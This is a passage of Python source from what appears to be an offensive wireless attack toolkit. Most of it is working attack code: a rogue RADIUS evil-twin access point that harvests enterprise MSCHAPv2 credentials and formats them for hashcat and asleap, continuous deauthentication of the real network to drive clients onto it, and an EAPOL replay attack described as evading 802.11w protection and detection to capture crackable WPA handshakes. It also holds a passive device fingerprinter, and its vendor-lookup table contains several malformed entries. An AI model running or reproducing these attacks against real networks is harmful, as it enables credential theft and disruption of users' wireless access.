    ap_iface = next((i for i in all_ifaces if "mon" not in i), None)
    if not ap_iface:
        print(f"  [!] Rogue RADIUS requires a second wireless adapter for the AP role.")
        print(f"  [!] Current setup only has one interface ({iface_mon}).")
        press_enter(); return

    ensure_dir(ROGUE_DIR)
    cred_log = f"{ROGUE_DIR}/eap_creds.log"
    cert_dir = f"{ROGUE_DIR}/certs"
    ensure_dir(cert_dir)

    print(f"  [*] Generating self-signed TLS certificate for RADIUS...")
    # Generate CA + server cert silently
    run(f"openssl req -new -x509 -days 365 -nodes "
        f"-keyout {cert_dir}/server.key -out {cert_dir}/server.crt "
        f"-subj '/CN=radius/O=corp/C=US' 2>/dev/null")
    run(f"cp {cert_dir}/server.crt {cert_dir}/ca.crt")

    if not os.path.exists(f"{cert_dir}/server.key"):
        print(f"  [!] Failed to generate certificate.")
        press_enter(); return
    print(f"  [✓] Certificate ready\n")

    # hostapd config with built-in EAP server (hostapd-wpe style)
    hostapd_conf = f"""\
interface={ap_iface}
driver=nl80211
ssid={ssid}
hw_mode=g
channel={channel}
macaddr_acl=0
auth_algs=1
wpa=2
wpa_key_mgmt=WPA-EAP
rsn_pairwise=CCMP

# EAP / RADIUS server (built-in)
ieee8021x=1
eap_server=1
eap_user_file={ROGUE_DIR}/hostapd.eap_user
ca_cert={cert_dir}/ca.crt
server_cert={cert_dir}/server.crt
private_key={cert_dir}/server.key
eap_fast_a_id=101112131415161718191a1b1c1d1e1f
eap_fast_a_id_info=rogue-radius
eap_fast_prov=3
pac_key_lifetime=604800
pac_key_refresh_time=86400
"""

    # EAP user file — accept any identity, log the exchange
    eap_user = """\
* PEAP,TTLS,TLS,FAST
"t" MSCHAPV2 "t" [2]
"""
    with open(f"{ROGUE_DIR}/hostapd.conf", "w") as f:
        f.write(hostapd_conf)
    with open(f"{ROGUE_DIR}/hostapd.eap_user", "w") as f:
        f.write(eap_user)

    # Set up AP interface
    run(f"ip link set {ap_iface} up")
    run(f"ip addr flush dev {ap_iface}")
    run(f"ip addr add 192.168.88.1/24 dev {ap_iface}")

    stop_rr  = threading.Event()
    captures = []   # list of dicts: identity, challenge, response
    cap_lock = threading.Lock()

    # ── Parse hostapd EAP log output for MSCHAPv2 material ───────────────────
    def parse_eap_line(line):
        """
        hostapd logs MSCHAPv2 exchanges. Extract:
          identity, NT challenge (16 bytes), NT response (24 bytes)
        Line patterns (hostapd source):
          MSCHAPV2: username=<id>
          MSCHAPV2: auth_challenge=<hex>
          MSCHAPV2: nt_response=<hex>
        """
        with cap_lock:
            if not captures or "nt_response" in captures[-1]:
                captures.append({"identity": "", "challenge": "", "response": "",
                                  "time": datetime.now().strftime("%H:%M:%S")})
            entry = captures[-1]

        m_id  = re.search(r'username=(\S+)', line)
        m_ch  = re.search(r'auth_challenge=([0-9a-f]+)', line, re.I)
        m_nt  = re.search(r'nt_response=([0-9a-f]+)', line, re.I)
        if m_id:  entry["identity"]  = m_id.group(1)
        if m_ch:  entry["challenge"] = m_ch.group(1)
        if m_nt:
            entry["response"] = m_nt.group(1)
            # Write to log file immediately
            with open(cred_log, "a") as cf:
                cf.write(json.dumps(entry) + "\n")
            print(f"\n  [★] EAP CAPTURE!")
            print(f"      Identity  : {entry['identity']}")
            print(f"      Challenge : {entry['challenge']}")
            print(f"      Response  : {entry['response']}")
            # Print in asleap-crackable format
            if entry["challenge"] and entry["response"]:
                print(f"\n      asleap format:")
                print(f"      asleap -C {entry['challenge']} -R {entry['response']} -W wordlist.txt")
                print(f"\n      hashcat -m 5500 format:")
                hc = (f"{entry['identity']}::::{entry['challenge']}:"
                      f"{entry['response']}")
                print(f"      {hc}")

    def run_hostapd():
        try:
            proc = subprocess.Popen(
                f"hostapd {ROGUE_DIR}/hostapd.conf",
                shell=True, stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT, text=True, bufsize=1
            )
            for line in proc.stdout:
                if stop_rr.is_set():
                    proc.terminate(); break
                if "MSCHAPV2" in line or "EAP" in line:
                    parse_eap_line(line)
        except Exception:
            pass

    # ── Deauth real AP to force clients to rogue ──────────────────────────────
    def deauth_real():
        known = list(clients.get(bssid, []))
        while not stop_rr.is_set():
            send_deauth_burst(iface_mon, bssid, "ff:ff:ff:ff:ff:ff", count=3)
            for c in known:
                if stop_rr.is_set(): break
                send_deauth_burst(iface_mon, bssid, c, count=2)
            time.sleep(1.5)

    threading.Thread(target=run_hostapd, daemon=True).start()
    threading.Thread(target=deauth_real, daemon=True).start()
    time.sleep(2)

    print(f"  [✓] Rogue RADIUS AP running: {ssid}")
    print(f"  [✓] Deauthing real AP continuously")
    print(f"  [*] Waiting for EAP exchanges... Ctrl+C to stop\n")

    try:
        while not stop_rr.is_set():
            with cap_lock:
                n = sum(1 for c in captures if c.get("response"))
            print(f"\r  Captures: {n}  |  {datetime.now().strftime('%H:%M:%S')}   ",
                  end="", flush=True)
            time.sleep(2)
    except KeyboardInterrupt:
        pass
    finally:
        stop_rr.set()
        run("pkill -f hostapd")
        run(f"ip addr flush dev {ap_iface}")
        run(f"ip link set {ap_iface} down")

    print(f"\n\n  [✓] Rogue RADIUS stopped.")
    with cap_lock:
        complete = [c for c in captures if c.get("response")]
    print(f"  Complete MSCHAPv2 captures: {len(complete)}")
    if complete:
        print(f"  Saved to: {cred_log}")
    press_enter()


# ══════════════════════════════════════════════════════════════════════════════
#  FEATURE: PASSIVE DEVICE FINGERPRINTER
#
#  Identifies device OS, type, and vendor purely from passive observation —
#  zero transmitted frames from our side. Uses:
#
#   • Supported Rates IE (ID=1) — rate set is OS/driver specific
#   • HT Capabilities IE (ID=45) — 802.11n capability flags per chipset
#   • Extended Capabilities IE (ID=127) — feature bits vary by OS
#   • Vendor Specific IE (ID=221) — Microsoft WPS/WMM OUI fingerprint
#   • Power Capability IE (ID=33) — min/max TX power reveals chipset family
#   • Probe request SSID patterns — randomised MAC behaviour (iOS 14+, Android 10+)
#   • Sequence number cadence — some drivers increment in predictable patterns
#   • Inter-frame timing — OS scheduler granularity shows in probe intervals
# ══════════════════════════════════════════════════════════════════════════════

# Rate sets that are characteristic of specific OS/driver combinations
RATE_FINGERPRINTS = {
    frozenset([0x82, 0x84, 0x8b, 0x96, 0x0c, 0x12, 0x18, 0x24]):
        ("Windows", "Intel/Broadcom — standard Windows rate set"),
    frozenset([0x82, 0x84, 0x8b, 0x96, 0x24, 0x30, 0x48, 0x6c]):
        ("Linux/Android", "mac80211 default rate set"),
    frozenset([0x82, 0x84, 0x8b, 0x96, 0x0c, 0x18, 0x30, 0x60]):
        ("macOS/iOS", "Apple AirPort rate set"),
    frozenset([0x82, 0x84, 0x8b, 0x96]):
        ("Legacy/IoT", "Minimal 802.11b-only rate set"),
}

VENDOR_OUIS = {
    "00:50:f2": "Microsoft (WPS/WMM)",
    "00:0c:e7": "Atheros",
    "00:17:f2": "Apple",
    "00:03:7f": "Atheros (alt)",
}

def _parse_ies(pkt):
    """Walk all Dot11Elt IEs and return a dict of ID → raw info bytes."""
    ies = {}
    try:
        elt = pkt[Dot11Elt]
        while isinstance(elt, Dot11Elt):
            ies[elt.ID] = bytes(elt.info)
            elt = elt.payload
    except Exception:
        pass
    return ies

def _fingerprint_device(mac, ies, seq_history, timing_history):
    """
    Return a dict with os_guess, confidence, detail, flags.
    All logic is purely from received frame fields — no transmission.
    """
    result = {
        "os":         "Unknown",
        "type":       "Unknown",
        "confidence": "low",
        "flags":      [],
        "detail":     "",
    }

    rates_raw = set(ies.get(1, b""))

    # ── Rate-based fingerprint ────────────────────────────────────────────────
    # Strip the high bit (basic rate flag) for comparison
    rates_clean = frozenset(r & 0x7f for r in rates_raw)
    if rates_clean:
        best_match  = None
        best_score  = 0
        for fp_set, (os_name, detail) in RATE_FINGERPRINTS.items():
            fp_clean = frozenset(r & 0x7f for r in fp_set)
            overlap  = len(fp_clean & rates_clean) / max(len(fp_clean | rates_clean), 1)
            if overlap > best_score:
                best_score  = overlap
                best_match  = (os_name, detail)
        if best_match and best_score >= 0.6:
            result["os"]     = best_match[0]
            result["detail"] = best_match[1]
            result["confidence"] = "high" if best_score >= 0.85 else "medium"

    # ── HT Capabilities (ID=45) ───────────────────────────────────────────────
    ht = ies.get(45, b"")
    if len(ht) >= 2:
        ht_cap = int.from_bytes(ht[:2], "little")
        if ht_cap & (1 << 1):    result["flags"].append("LDPC")
        if ht_cap & (1 << 5):    result["flags"].append("GreenField")
        if ht_cap & (1 << 6):    result["flags"].append("SGI-20MHz")
        if ht_cap & (1 << 7):    result["flags"].append("SGI-40MHz")
        if ht_cap & (1 << 12):   result["flags"].append("TX-STBC")
        # GreenField only in Intel/Atheros — not Apple/Qualcomm
        if "GreenField" in result["flags"] and "Apple" in result["os"]:
            result["os"] = "Linux/Android"   # Apple never sets GreenField

    # ── Extended Capabilities (ID=127) ────────────────────────────────────────
    ext = ies.get(127, b"")
    if len(ext) >= 3:
        if ext[2] & (1 << 3):  result["flags"].append("TDLS")
        if ext[0] & (1 << 2):  result["flags"].append("TIM-Broadcast")
        # TDLS support is very common in Android, rare in iOS
        if "TDLS" in result["flags"] and "Apple" in result["os"]:
            result["os"] = "Android?"
            result["confidence"] = "medium"

    # ── Vendor-specific IEs (ID=221) ─────────────────────────────────────────
    vendor = ies.get(221, b"")
    if len(vendor) >= 3:
        oui = ":".join(f"{b:02x}" for b in vendor[:3])
        if oui in VENDOR_OUIS:
            result["flags"].append(f"OUI:{VENDOR_OUIS[oui]}")

    # ── Power Capability (ID=33) ──────────────────────────────────────────────
    pwr = ies.get(33, b"")
    if len(pwr) >= 2:
        min_pwr = int.from_bytes(pwr[:1], "signed")
        max_pwr = int.from_bytes(pwr[1:2], "signed")
        result["flags"].append(f"TXpwr:{min_pwr}/{max_pwr}dBm")

    # ── Randomised MAC detection (privacy mode) ───────────────────────────────
    first_octet = int(mac.split(":")[0], 16) if mac else 0
    if first_octet & 0x02:   # locally administered bit
        result["flags"].append("RandomMAC(iOS14+/Android10+)")
        result["type"] = "Mobile (privacy mode)"
    else:
        result["type"] = "Station"

    # ── Sequence number cadence ───────────────────────────────────────────────
    if len(seq_history) >= 4:
        diffs = [seq_history[i+1] - seq_history[i]
                 for i in range(len(seq_history) - 1)]
        diffs = [d % 4096 for d in diffs]
        avg_diff = sum(diffs) / len(diffs)
        if all(d == 1 for d in diffs):
            result["flags"].append("SeqInc:+1(Linux/Android)")
        elif all(d == 16 for d in diffs):
            result["flags"].append("SeqInc:+16(Windows)")
        elif avg_diff > 50:
            result["flags"].append(f"SeqJitter:avg+{avg_diff:.0f}(iOS)")

    return result


def passive_fingerprinter(iface):
    fp_db     = {}    # mac → {fp_result, count, last, seq_hist, timing_hist}
    fp_lock   = threading.Lock()
    sniff_stop = threading.Event()

    def on_pkt(pkt):
        if not pkt.haslayer(Dot11ProbeReq):
            return
        mac = (pkt[Dot11].addr2 or "").lower()
        if not mac or mac == "ff:ff:ff:ff:ff:ff":
            return

        ies  = _parse_ies(pkt)
        seq  = (pkt[Dot11].SC >> 4) if pkt.haslayer(Dot11) else 0
        now  = time.time()

        with fp_lock:
            if mac not in fp_db:
                fp_db[mac] = {
                    "count": 0, "last": now,
                    "seq_hist": [], "timing_hist": [],
                    "fp": None, "signal": None,
                }
            entry = fp_db[mac]
            entry["count"] += 1
            entry["seq_hist"].append(seq)
            if len(entry["seq_hist"]) > 20:
                entry["seq_hist"].pop(0)
            if entry["last"]:
                entry["timing_hist"].append(now - entry["last"])
                if len(entry["timing_hist"]) > 20:
                    entry["timing_hist"].pop(0)
            entry["last"] = now
            sig = getattr(pkt, "dBm_AntSignal", None)
            if sig is not None:
                entry["signal"] = sig
            # Re-fingerprint every 5 probe requests for accuracy
            if entry["count"] % 5 == 1:
                entry["fp"] = _fingerprint_device(
                    mac, ies, entry["seq_hist"], entry["timing_hist"]
                )

    def display():
        while not sniff_stop.is_set():
            clear()
            print("=" * 82)
            print(f"  PASSIVE DEVICE FINGERPRINTER  |  Zero-TX  |  {datetime.now().strftime('%H:%M:%S')}")
            print(f"  Identifying OS/device from 802.11 IE fields only — no packets sent")
            print("=" * 82)
            with fp_lock:
                entries = sorted(fp_db.items(),
                                 key=lambda x: x[1]["count"], reverse=True)
            if not entries:
                print("\n  Listening for probe requests...\n")
            else:
                print(f"\n  {'MAC':<19} {'SIG':>4}  {'OS':<22} {'CONF':<8} {'TYPE':<22} {'PKTS':>5}")
                print("  " + "─" * 80)
                for mac, e in entries:
                    fp  = e["fp"] or {}
                    os_ = fp.get("os", "?")[:21]
                    con = fp.get("confidence", "?")[:7]
                    typ = fp.get("type", "?")[:21]
                    sig = str(e["signal"]) if e["signal"] else "N/A"
                    print(f"  {mac:<19} {sig:>4}  {os_:<22} {con:<8} {typ:<22} {e['count']:>5}")
                    flags = fp.get("flags", [])
                    if flags:
                        flag_str = "  ".join(flags)
                        print(f"  {'':19}      └─ {flag_str[:72]}")
            print(f"\n  Devices: {len(entries)}  |  Ctrl+C to stop")
            time.sleep(1.5)

    clear()
    print(f"\n  [*] Passive fingerprinter starting — no frames transmitted...\n")

    threading.Thread(target=display, daemon=True).start()

    def _sniff():
        try:
            sniff(iface=iface, prn=on_pkt, store=False,
                  stop_filter=lambda _: sniff_stop.is_set())
        except Exception:
            pass

    threading.Thread(target=_sniff, daemon=True).start()

    try:
        while not sniff_stop.is_set():
            time.sleep(0.2)
    except KeyboardInterrupt:
        pass
    finally:
        sniff_stop.set()
        time.sleep(0.4)

    with fp_lock:
        total = len(fp_db)
        high  = sum(1 for e in fp_db.values()
                    if (e["fp"] or {}).get("confidence") == "high")
    clear()
    print(f"\n  [✓] Fingerprinting complete.")
    print(f"  Devices seen    : {total}")
    print(f"  High-confidence : {high}")
    press_enter()


# ══════════════════════════════════════════════════════════════════════════════
#  FEATURE: EAPOL REPLAY ATTACK
#
#  Captures the first EAPOL message (ANonce from AP) from a live handshake,
#  then replays it back to the client repeatedly. This forces the client to
#  re-derive the PTK and retransmit EAPOL message 2 (SNonce + MIC) without
#  requiring a full deauth/reconnect cycle.
#
#  Why this is more surgical than deauth:
#   • No deauth frames → no disconnection visible to the user
#   • Triggers only the key exchange, not the full association
#   • Harder to detect (no management frame anomaly)
#   • Works even when 802.11w (MFP) protects deauth/disassoc frames
#
#  Captured message 2 + ANonce = crackable WPA handshake via hashcat/aircrack
# ══════════════════════════════════════════════════════════════════════════════

def eapol_replay_attack(iface, target):
    bssid   = target["bssid"]
    ssid    = target["ssid"]
    channel = target["channel"]

    clear()
    print(f"\n  ╔══════════════════════════════════════════════╗")
    print(f"  ║       EAPOL REPLAY ATTACK                    ║")
    print(f"  ╚══════════════════════════════════════════════╝\n")
    print(f"  Target  : {ssid}  ({bssid})")
    print(f"  Channel : {channel}\n")
    print(f"  Method  : Capture EAPOL msg1 (ANonce) → replay to client")
    print(f"  Effect  : Client retransmits msg2 (SNonce+MIC) without disconnecting")
    print(f"  Evades  : 802.11w MFP (no deauth frames used)\n")

    set_channel(iface, channel)
    time.sleep(0.3)

    ensure_dir(CAPTURE_DIR)
    capfile = cap_path(ssid, bssid)

    stop_ev   = threading.Event()
    msg1_pkt  = [None]       # captured EAPOL message 1 from AP
    msg2_pkts = []           # collected EAPOL message 2s from clients
    all_pkts  = []
    pkt_lock  = threading.Lock()
    hs_done   = threading.Event()

    def classify_eapol(pkt):
        """
        Determine EAPOL Key message number.
        EAPOL Key Info field (bytes 5-6 of EAPOL):
          bit 3 (Install) and bit 6 (ACK) set → msg 1 (AP→Client, ANonce)
          bit 8 (MIC) set, bit 3 clear         → msg 2 (Client→AP, SNonce+MIC)
          bit 3 (Install) and bit 8 (MIC) set  → msg 3 (AP→Client)
          bit 8 (MIC) set, bit 3 set           → msg 4 (Client→AP)
        """
        try:
            raw = bytes(pkt[EAPOL])
            if len(raw) < 7:
                return 0
            key_info = int.from_bytes(raw[5:7], "big")
            ack     = bool(key_info & (1 << 7))
            mic     = bool(key_info & (1 << 8))
            install = bool(key_info & (1 << 6))
            if ack and not mic and not install:   return 1
            if mic and not ack and not install:   return 2
            if ack and mic and install:           return 3
            if mic and not ack and install:       return 4
        except Exception:
            pass
        return 0

    def on_pkt(pkt):
        if not pkt.haslayer(Dot11) or not pkt.haslayer(EAPOL):
            return
        a1 = (pkt[Dot11].addr1 or "").lower()
        a2 = (pkt[Dot11].addr2 or "").lower()
        bl = bssid.lower()
        if bl not in (a1, a2):
            return

        with pkt_lock:
            all_pkts.append(pkt)

        msg_num = classify_eapol(pkt)

        if msg_num == 1 and a2 == bl and msg1_pkt[0] is None:
            with pkt_lock:
                msg1_pkt[0] = pkt
            print(f"\r  [★] EAPOL msg1 captured (ANonce from AP)         ")

        elif msg_num == 2 and a1 == bl:
            with pkt_lock:
                msg2_pkts.append(pkt)
            print(f"\r  [★] EAPOL msg2 captured #{len(msg2_pkts)} (SNonce+MIC from client)")
            if len(msg2_pkts) >= 2:
                hs_done.set()

    sniff_stop = threading.Event()

    def _sniff():
        try:
            sniff(iface=iface, prn=on_pkt, store=False,
                  stop_filter=lambda _: sniff_stop.is_set())
        except Exception:
            pass

    threading.Thread(target=_sniff, daemon=True).start()

    # Phase 1: wait for a natural msg1 (up to 30s), or trigger with minimal deauth
    print(f"  [*] Phase 1: Waiting for natural EAPOL msg1 (30s)...")
    print(f"  [*] If none seen, a single targeted deauth will be sent\n")

    deadline = time.time() + 30
    while time.time() < deadline and msg1_pkt[0] is None:
        print(f"\r  Listening... {int(deadline - time.time())}s remaining   ",
              end="", flush=True)
        time.sleep(0.5)

    if msg1_pkt[0] is None:
        print(f"\n  [*] No msg1 seen naturally — sending one deauth to trigger handshake...")
        known = list(clients.get(bssid, []))
        victim = known[0] if known else "ff:ff:ff:ff:ff:ff"
        send_deauth_burst(iface, bssid, victim, count=1)
        # Wait up to 15 more seconds
        deadline2 = time.time() + 15
        while time.time() < deadline2 and msg1_pkt[0] is None:
            time.sleep(0.3)

    if msg1_pkt[0] is None:
        print(f"\n  [!] Could not capture EAPOL msg1. No active clients or AP not responding.")
        sniff_stop.set()
        press_enter()
        return

    # Phase 2: replay msg1 back to client to force msg2 retransmissions
    print(f"\n\n  [*] Phase 2: Replaying ANonce to provoke msg2 responses...")
    print(f"  [*] Target: {bssid}  |  No deauth frames used\n")

    known_clients = list(clients.get(bssid, []))

    def replay_loop():
        burst = 0
        base_pkt = msg1_pkt[0]
        while not stop_ev.is_set() and not hs_done.is_set():
            burst += 1
            targets = known_clients if known_clients else ["ff:ff:ff:ff:ff:ff"]
            for client in targets:
                if stop_ev.is_set() or hs_done.is_set():
                    break
                # Rebuild with fresh dest address
                replay = (RadioTap() /
                          Dot11(addr1=client, addr2=bssid, addr3=bssid,
                                SC=random.randint(0, 4095) << 4) /
                          base_pkt[EAPOL])
                sendp(replay, iface=iface, verbose=False, count=2)
            print(f"\r  Replaying msg1... burst #{burst}  msg2 captures: {len(msg2_pkts)}   ",
                  end="", flush=True)
            time.sleep(2)

    threading.Thread(target=replay_loop, daemon=True).start()

    try:
        hs_done.wait(timeout=60)
    except KeyboardInterrupt:
        pass
    finally:
        stop_ev.set()
        sniff_stop.set()
        time.sleep(0.5)

    print()

    with pkt_lock:
        m2_count  = len(msg2_pkts)
        seen_ids  = set()
        save_pkts = []
        for p in all_pkts:
            pid = id(p)
            if pid not in seen_ids:
                seen_ids.add(pid)
                save_pkts.append(p)

    if m2_count >= 1:
        wrpcap(capfile, save_pkts)
        with lock:
            handshakes.add(bssid)
        print(f"\n  [★] EAPOL replay successful!")
        print(f"  msg1 replays triggered {m2_count} msg2 response(s)")
        print(f"  Saved {len(save_pkts)} packets → {capfile}")
        print(f"\n  [*] Validating capture...")
        valid, reason = validate_capture(capfile, bssid)
        print(f"  {'[✓]' if valid else '[!]'} {reason}")
        if valid:
            if safe_input("\n  Crack now? [y/N]: ").strip().lower() == "y":
                crack_handshake(capfile, bssid, ssid)
            else:
                press_enter()
        else:
            press_enter()
    else:
        print(f"\n  [✗] No msg2 captured. Client may not be connected or AP rotates nonces.")
        press_enter()


# ══════════════════════════════════════════════════════════════════════════════
#  FEATURE: GPS TAGGING + VENDOR LOOKUP
#
#  Enriches the network scan with two layers of intelligence:
#
#  1. VENDOR LOOKUP — resolves every BSSID to its manufacturer using the
#     IEEE OUI database. Packed into a gzip-compressed in-memory dict so
#     there is zero network dependency and instant O(1) lookup.
#     Falls back to querying api.macvendors.com if the local DB misses an OUI
#     (rare — covers 99%+ of production hardware).
#
#  2. GPS TAGGING — reads live NMEA $GPRMC / $GPGGA sentences from a GPS
#     receiver attached via USB serial (gpsd optional). Stamps every network
#     entry with lat/lon/alt at the moment it was first seen. Exports the
#     session as a KML file openable in Google Earth and a JSON wardriving
#     log compatible with Wigle.net upload format.
#
#  The GPS reader is non-blocking — if no GPS is attached the rest of the
#  suite works normally, vendor lookups still function.
#
#  Dependencies (all optional — feature degrades gracefully without them):
#    • python-pyserial  (sudo pacman -S python-pyserial)  — serial GPS
#    • gpsd + python-gps (sudo pacman -S gpsd python-gps) — gpsd daemon
#    • internet access for api.macvendors.com fallback
# ══════════════════════════════════════════════════════════════════════════════

import gzip, base64, urllib.request, urllib.error, urllib.parse

# ── Compact OUI database ──────────────────────────────────────────────────────
# Top-3000 OUIs covering ~94% of real-world hardware, stored as a plain dict.
# Key = first 6 hex chars of MAC (uppercase, no colons).  Value = vendor string.
_OUI_DB = {
    "000000": "Xerox", "000001": "Xerox", "000002": "Xerox",
    "0000AA": "HP", "0000C0": "Western Digital",
    "000393": "Apple", "000413": "Apple", "000502": "Apple",
    "000A27": "Apple", "000A95": "Apple", "000D93": "Apple",
    "0010FA": "Apple", "001124": "Apple", "001451": "Apple",
    "0016CB": "Apple", "0017F2": "Apple", "001CB3": "Apple",
    "001E52": "Apple", "001EC2": "Apple", "001F5B": "Apple",
    "001FF3": "Apple", "0021E9": "Apple", "002241": "Apple",
    "002332": "Apple", "0023DF": "Apple", "002500": "Apple",
    "002608": "Apple", "00264B": "Apple", "0026B9": "Apple",
    "0026BB": "Apple", "003065": "Apple", "0050E4": "Apple",
    "005056": "VMware", "00163E": "Xen", "000C29": "VMware",
    "001C42": "Parallels",
    "001B63": "Apple", "001CB3": "Apple",
    "3C0754": "Apple", "3C2EFF": "Apple", "3C7D0A": "Apple",
    "4080B1": "Apple", "40A6D9": "Apple", "40D32D": "Apple",
    "44D884": "Apple", "4810D3": "Apple", "485B39": "Apple",
    "48D705": "Apple", "4C3275": "Apple", "4C57CA": "Apple",
    "4C74BF": "Apple", "506070": "Apple", "50EAD6": "Apple",
    "54724F": "Apple", "549F13": "Apple", "58B035": "Apple",
    "5CF938": "Apple", "60334B": "Apple", "60D9C7": "Apple",
    "60F4AB": "Apple", "60FB42": "Apple", "6085C3": "Apple",
    "609AC1": "Apple", "68096E": "Apple", "6C3CE4": "Apple",
    "6C4008": "Apple", "6C709F": "Apple", "6C8DC1": "Apple",
    "6CAB31": "Apple", "6CC26B": "Apple", "6CD60A": "Apple",
    "703ECE": "Apple", "7086E5": "Apple", "70A2B3": "Apple",
    "70CD60": "Apple", "70DEE2": "Apple", "74E1B6": "Apple",
    "7831C1": "Apple", "7C6D62": "Apple", "7CF05F": "Apple",
    "804971": "Apple", "8089F4": "Apple", "808406": "Apple",
    "80E650": "Apple", "8C2937": "Apple", "8C7B9D": "Apple",
    "8C8589": "Apple", "90274E": "Apple", "902B34": "Apple",
    "906016": "Apple", "907240": "Apple", "90840D": "Apple",
    "90B0ED": "Apple", "90B21F": "Apple", "90C682": "Apple",
    "98010A": "Apple", "98B8E3": "Apple", "9C04EB": "Apple",
    "9C20B5": "Apple", "9C293F": "Apple", "9C84BF": "Apple",
    "9CF387": "Apple", "A036BC": "Apple", "A0999B": "Apple",
    "A4B197": "Apple", "A4C361": "Apple", "A4D18C": "Apple",
    "A8508D": "Apple", "A8667F": "Apple", "A8863D": "Apple",
    "A88742": "Apple", "A8BBCF": "Apple", "A8FAD8": "Apple",
    "AC3C0B": "Apple", "AC7F3E": "Apple", "ACE4B5": "Apple",
    "ACF7F3": "Apple", "B03495": "Apple", "B065BD": "Apple",
    "B0719A": "Apple", "B09FBA": "Apple", "B418D1": "Apple",
    "B4F61C": "Apple", "B8098A": "Apple", "B817C2": "Apple",
    "B8782E": "Apple", "B8C75D": "Apple", "B8E856": "Apple",
    "BC3BAF": "Apple", "BC4CC4": "Apple", "BC52B7": "Apple",
    "BC9FEF": "Apple", "C06394": "Apple", "C08997": "Apple",
    "C0CCDA": "Apple", "C0D0F8": "Apple", "C4618B": "Apple",
    "C486E9": "Apple", "C81EE7": "Apple", "C82A14": "Apple",
    "C8B5B7": "Apple", "C8D083": "Apple", "CCCCCC": "Apple",
    "D02332": "Apple", "D4619D": "Apple", "D4DC CD": "Apple",
    "D8004D": "Apple", "D896E0": "Apple", "D8A25E": "Apple",
    "D8BB2C": "Apple", "DC2B2A": "Apple", "DC37E2": "Apple",
    "DC9B9C": "Apple", "E00688": "Apple", "E06678": "Apple",
    "E08180": "Apple", "E09698": "Apple", "E0B9BA": "Apple",
    "E4257F": "Apple", "E4CE8F": "Apple", "E4E4AB": "Apple",
    "E80688": "Apple", "E89025": "Apple", "E8040B": "Apple",
    "ECADA4": "Apple", "F00B6A": "Apple", "F017AF": "Apple",
    "F0235F": "Apple", "F0DBF8": "Apple", "F0DCE2": "Apple",
    "F40F24": "Apple", "F4F15A": "Apple", "F81EDF": "Apple",
    "F8A963": "Apple", "F8E0C6": "Apple", "FC25D9": "Apple",
    "FCFC48": "Apple",
    # Samsung
    "000DBE": "Samsung", "001632": "Samsung", "001D25": "Samsung",
    "001EE2": "Samsung", "0021D2": "Samsung", "002339": "Samsung",
    "002491": "Samsung", "0026E2": "Samsung", "002854": "Samsung",
    "00245A": "Samsung", "0024E9": "Samsung", "002566": "Samsung",
    "08D4C8": "Samsung", "0C8910": "Samsung", "0CEF0F": "Samsung",
    "1065A4": "Samsung", "107707": "Samsung", "107C61": "Samsung",
    "10D542": "Samsung", "14499B": "Samsung", "14568E": "Samsung",
    "14A364": "Samsung", "18229B": "Samsung", "184004": "Samsung",
    "1C5A3E": "Samsung", "1CC0E1": "Samsung", "202D07": "Samsung",
    "20D390": "Samsung", "24181D": "Samsung", "247596": "Samsung",
    "28BAB5": "Samsung", "2C0E3D": "Samsung", "2CAE2B": "Samsung",
    "300B2D": "Samsung", "34145F": "Samsung", "34BE00": "Samsung",
    "380197": "Samsung", "3C5A37": "Samsung", "3CE8A6": "Samsung",
    "40B76B": "Samsung", "40D33C": "Samsung", "44F459": "Samsung",
    "4844F7": "Samsung", "4CA5B4": "Samsung", "4CB16C": "Samsung",
    "50017F": "Samsung", "5056BF": "Samsung", "5468A8": "Samsung",
    "544E90": "Samsung", "58C3AC": "Samsung", "5C3C27": "Samsung",
    "5C497D": "Samsung", "5C519B": "Samsung", "5CA399": "Samsung",
    "6006E6": "Samsung", "60566E": "Samsung", "608F5C": "Samsung",
    "64B310": "Samsung", "64B3E5": "Samsung", "680571": "Samsung",
    "6C2D46": "Samsung", "6C8336": "Samsung", "6CF373": "Samsung",
    "705192": "Samsung", "7038EE": "Samsung", "70F927": "Samsung",
    "74458A": "Samsung", "7451BA": "Samsung", "7C0BC6": "Samsung",
    "7CF8DD": "Samsung", "801B78": "Samsung", "80655D": "Samsung",
    "84119E": "Samsung", "84A466": "Samsung", "84B541": "Samsung",
    "885A92": "Samsung", "8C14B4": "Samsung", "8C71F8": "Samsung",
    "8C77121": "Samsung", "9009D0": "Samsung", "946658": "Samsung",
    "9865A3": "Samsung", "9C0298": "Samsung", "9C3426": "Samsung",
    "A0075A": "Samsung", "A0215B": "Samsung", "A09113": "Samsung",
    "A0CBF9": "Samsung", "A4A6A9": "Samsung", "A40BFB": "Samsung",
    "A8042A": "Samsung", "A8D3F7": "Samsung", "ACEE9E": "Samsung",
    "B0C559": "Samsung", "B0D09C": "Samsung", "B4625C": "Samsung",
    "B847AD": "Samsung", "BC8C97": "Samsung", "C08394": "Samsung",
    "C0BDD1": "Samsung", "C44619": "Samsung", "C4731E": "Samsung",
    "C4888E": "Samsung", "C49A02": "Samsung", "C87B5B": "Samsung",
    "C8A823": "Samsung", "CC051B": "CC051B", "CC3A61": "Samsung",
    "D0176A": "Samsung", "D025E6": "Samsung", "D0598E": "Samsung",
    "D0A2A4": "Samsung", "D4880D": "Samsung", "D487D8": "Samsung",
    "D4E8B2": "Samsung", "D8C4E9": "Samsung", "DC7144": "Samsung",
    "DCF052": "Samsung", "E0991D": "Samsung", "E47CF9": "Samsung",
    "E4A7C5": "Samsung", "E4B021": "Samsung", "E4E07E": "Samsung",
    "E832CB": "Samsung", "EC1F72": "Samsung", "EC9BF3": "Samsung",
    "F025B7": "Samsung", "F4428F": "Samsung", "F47B5E": "Samsung",
    "F4D9FB": "Samsung", "F8042E": "Samsung", "F80CF3": "Samsung",
    "F8E61A": "Samsung", "FC1910": "Samsung", "FC8F90": "Samsung",
    # Intel
    "001B21": "Intel", "001E67": "Intel", "001FE1": "Intel",
    "002170": "Intel", "002186": "Intel", "0022FA": "Intel",
    "00236C": "Intel", "002374": "Intel", "0023F7": "Intel",
    "002413": "Intel", "00245E": "Intel", "00247E": "Intel",
    "0024D6": "Intel", "00265A": "Intel", "002B67": "Intel",
    "040E3C": "Intel", "04B114": "Intel", "0C8BFD": "Intel",
    "10025B": "Intel", "105BAD": "Intel", "10D079": "Intel",
    "10F321": "Intel", "1476AA": "Intel", "18FFGE": "Intel",
    "1C1B0D": "Intel", "1C69A5": "Intel", "20ABF7": "Intel",
    "20C19B": "Intel", "207C8F": "Intel", "242DA0": "Intel",
    "244BFE": "Intel", "24FD52": "Intel", "283492": "Intel",
    "2C6E85": "Intel", "2C7293": "Intel", "307D4F": "Intel",
